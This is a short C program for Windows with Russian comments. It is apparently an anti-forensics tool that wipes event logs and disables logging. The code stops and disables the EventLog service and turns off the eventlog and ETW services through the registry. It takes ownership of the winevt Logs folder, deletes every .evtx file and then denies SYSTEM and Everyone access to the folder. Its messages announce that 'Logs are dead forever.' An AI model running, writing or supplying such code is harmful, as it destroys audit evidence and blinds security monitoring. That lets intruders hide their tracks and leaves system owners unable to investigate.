#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

BOOL set_reg_dword(HKEY root, const char* subkey, const char* value, DWORD data) {
    HKEY hKey;
    if (RegOpenKeyExA(root, subkey, 0, KEY_SET_VALUE, &hKey) != ERROR_SUCCESS) return FALSE;
    LONG res = RegSetValueExA(hKey, value, 0, REG_DWORD, (const BYTE*)&data, sizeof(data));
    RegCloseKey(hKey);
    return (res == ERROR_SUCCESS);
}

int main(void) {
    printf("[*] Nuking EventLog and ETW providers...\n");

    // 1. Останавливаем и отключаем службу
    system("sc stop EventLog >nul 2>&1");
    system("sc config EventLog start= disabled >nul 2>&1");

    // 2. Блокируем драйвер eventlog.sys (он пишет в обход службы)
    set_reg_dword(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\eventlog", "Start", 4);

    // 3. Сносим права TrustedInstaller и забираем папку себе
    printf("[*] Taking ownership of Logs folder...\n");
    system("takeown /f C:\\Windows\\System32\\winevt\\Logs /r /d y >nul 2>&1");
    system("icacls C:\\Windows\\System32\\winevt\\Logs /grant Administrators:F /t >nul 2>&1");

    // 4. Удаляем сами файлы логов (все .evtx)
    printf("[*] Deleting .evtx files...\n");
    system("del /F /Q /S C:\\Windows\\System32\\winevt\\Logs\\*.evtx >nul 2>&1");

    // 5. Запрещаем системе и всем остальным даже смотреть в эту папку (полный лок)
    printf("[*] Locking directory permanently...\n");
    system("icacls C:\\Windows\\System32\\winevt\\Logs /deny SYSTEM:(OI)(CI)(F) >nul 2>&1");
    system("icacls C:\\Windows\\System32\\winevt\\Logs /deny Everyone:(OI)(CI)(F) >nul 2>&1");

    // 6. Выключаем сам сервис ETW (Event Tracing)
    printf("[*] Disabling ETW service...\n");
    set_reg_dword(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\EventTrace", "Start", 4);

    printf("[+] Done. Reboot required. Logs are dead forever.\n");
    printf("[*] Press Enter to exit...\n");
    getchar();
    return 0;
}
